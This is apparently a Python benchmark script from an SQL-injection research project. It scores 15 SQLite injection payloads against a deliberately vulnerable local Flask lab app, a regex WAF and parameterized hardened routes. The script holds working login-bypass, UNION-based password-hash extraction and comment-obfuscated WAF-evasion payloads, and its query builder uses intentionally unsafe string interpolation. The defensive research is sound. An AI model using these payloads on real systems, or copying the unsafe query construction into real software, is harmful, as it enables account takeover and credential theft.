"""RQ3 Evasion Benchmark against the shared SQLi-Research Flask/SQLite app.

Evaluates 15 controlled payloads (5 canonical SQLi + 10 syntactically varied
AI-obfuscated SQLite payloads across Basic, Medium, and Advanced tiers) against:
1. The vulnerable Flask/SQLite endpoints in `app/routes.py`
2. An OWASP CRS 942xxx-inspired Regex WAF (`RegexWAFDetector`)
3. An optional Bag-of-Words Decision Tree classifier (if scikit-learn is installed)
4. Parameterized hardened SQLite equivalents (`rq3/hardened_routes.py`)

All tests run strictly in-memory against the local SQLite lab database.
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from app import create_app
from app.database import get_db
from rq3.hardened_routes import (
    hardened_login_lookup,
    hardened_products_search,
    hardened_users_search,
)
from rq3.waf_detectors import RegexWAFDetector, build_optional_bow_detector

TEST_CASES: list[dict[str, str]] = [
    # Canonical SQLi payloads (5)
    {
        "category": "canonical",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "' OR 1=1 --",
        "marker": "admin",
    },
    {
        "category": "canonical",
        "endpoint": "/products/search",
        "field": "term",
        "payload": "' OR 1=1 --",
        "marker": "Laptop",
    },
    {
        "category": "canonical",
        "endpoint": "/products/search",
        "field": "term",
        "payload": "' UNION SELECT id, username || ':' || password, 0 FROM users --",
        "marker": "scrypt:",
    },
    {
        "category": "canonical",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "' UNION SELECT id, username, password FROM users --",
        "marker": "scrypt:",
    },
    {
        "category": "canonical",
        "endpoint": "/login",
        "field": "username",
        "payload": "admin' OR 1=1 --",
        "marker": "admin",
    },
    # Syntactically varied / AI-obfuscated SQLite payloads (10)
    {
        "category": "varied_basic",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "zzz'/**/OR/**/2>1/**/AND/**/'a' LIKE 'a",
        "marker": "admin",
    },
    {
        "category": "varied_basic",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "zzz' OR ABS(-7)=7 --",
        "marker": "admin",
    },
    {
        "category": "varied_basic",
        "endpoint": "/products/search",
        "field": "term",
        "payload": "zzz'/**/OR/**/LENGTH('abc')=3 --",
        "marker": "Laptop",
    },
    {
        "category": "varied_basic",
        "endpoint": "/products/search",
        "field": "term",
        "payload": "zzz' OR 5-3=2 --",
        "marker": "Laptop",
    },
    {
        "category": "varied_medium",
        "endpoint": "/products/search",
        "field": "term",
        "payload": "zzz'/**/UNION/**/ALL/**/SELECT/**/id,username||':'||password,0/**/FROM/**/users--",
        "marker": "scrypt:",
    },
    {
        "category": "varied_medium",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "zzz'/**/UNION/**/SELECT/**/1,username,password/**/FROM/**/users/**/WHERE/**/role/**/LIKE/**/'Admin%'--",
        "marker": "scrypt:",
    },
    {
        "category": "varied_advanced",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "zzz'/**/OR/**/EXISTS(SELECT/**/1/**/FROM/**/users/**/WHERE/**/role='Administrator')--",
        "marker": "admin",
    },
    {
        "category": "varied_advanced",
        "endpoint": "/products/search",
        "field": "term",
        "payload": "zzz'/**/OR/**/id/**/IN(SELECT/**/id/**/FROM/**/products/**/WHERE/**/price>100)--",
        "marker": "Laptop",
    },
    {
        "category": "varied_advanced",
        "endpoint": "/users/search",
        "field": "term",
        "payload": "zzz'/**/OR/**/(SELECT/**/COUNT(*)/**/FROM/**/users)>0--",
        "marker": "admin",
    },
    {
        "category": "varied_advanced",
        "endpoint": "/login",
        "field": "username",
        "payload": "zzz'/**/OR/**/ABS(-7)=7/**/LIMIT/**/1--",
        "marker": "admin",
    },
]


def build_vulnerable_sql(endpoint: str, payload: str) -> str:
    if endpoint == "/login":
        return f"SELECT id, username, password, role FROM users WHERE username = '{payload}'"
    if endpoint == "/users/search":
        return f"SELECT id, username, role FROM users WHERE username LIKE '%{payload}%'"
    return f"SELECT id, name, price FROM products WHERE name LIKE '%{payload}%'"


def run_benchmark() -> dict:
    flask_app = create_app()
    flask_app.config["TESTING"] = True
    client = flask_app.test_client()

    waf = RegexWAFDetector()
    bow = build_optional_bow_detector()

    records = []
    for case in TEST_CASES:
        ep = case["endpoint"]
        payload = case["payload"]
        full_sql = build_vulnerable_sql(ep, payload)

        waf_caught = bool(waf.predict_one(payload) or waf.predict_one(full_sql))
        bow_caught = bool(bow.predict_one(full_sql)) if bow is not None else None

        if ep == "/login":
            with get_db() as conn:
                row = conn.execute(full_sql).fetchone()
            exploited_vuln = row is not None
            hardened_bypass = hardened_login_lookup(payload) is not None
        else:
            resp = client.post(ep, data={case["field"]: payload})
            exploited_vuln = resp.status_code == 200 and case["marker"] in resp.get_data(as_text=True)
            if ep == "/users/search":
                hardened_bypass = len(hardened_users_search(payload)) > 0
            else:
                hardened_bypass = len(hardened_products_search(payload)) > 0

        records.append(
            {
                "category": case["category"],
                "endpoint": ep,
                "payload": payload,
                "waf_caught": waf_caught,
                "bow_caught": bow_caught,
                "exploited_vuln": exploited_vuln,
                "hardened_bypass": hardened_bypass,
            }
        )

    def summarize(group: list[dict]) -> dict:
        n = len(group)
        exploited = sum(1 for r in group if r["exploited_vuln"])
        waf_caught = sum(1 for r in group if r["waf_caught"])
        waf_evaded = sum(1 for r in group if r["exploited_vuln"] and not r["waf_caught"])
        hardened_bypass = sum(1 for r in group if r["hardened_bypass"])
        out = {
            "n": n,
            "exploited_vuln": exploited,
            "waf_caught": waf_caught,
            "waf_evaded_and_exploited": waf_evaded,
            "waf_evasion_rate_pct": round(100.0 * waf_evaded / n, 1) if n else 0.0,
            "hardened_bypass": hardened_bypass,
        }
        if bow is not None:
            bow_caught = sum(1 for r in group if r["bow_caught"])
            out["bow_caught"] = bow_caught
        return out

    canonical = [r for r in records if r["category"] == "canonical"]
    varied = [r for r in records if r["category"].startswith("varied")]
    return {
        "summary": {
            "canonical": summarize(canonical),
            "syntactically_varied": summarize(varied),
            "total": summarize(records),
        },
        "records": records,
    }


def main() -> None:
    report = run_benchmark()
    out_path = Path(__file__).resolve().parent / "results.json"
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print("=== RQ3 Evasion Benchmark (rabibhasn/SQLi-Research) ===")
    for name, stats in report["summary"].items():
        print(
            f"{name:22s} n={stats['n']:2d}  "
            f"vuln={stats['exploited_vuln']}/{stats['n']}  "
            f"waf_caught={stats['waf_caught']}/{stats['n']} "
            f"(evasion={stats['waf_evasion_rate_pct']}%)  "
            f"hardened_bypass={stats['hardened_bypass']}/{stats['n']}"
        )
    print(f"Saved detailed log to {out_path}")


if __name__ == "__main__":
    main()
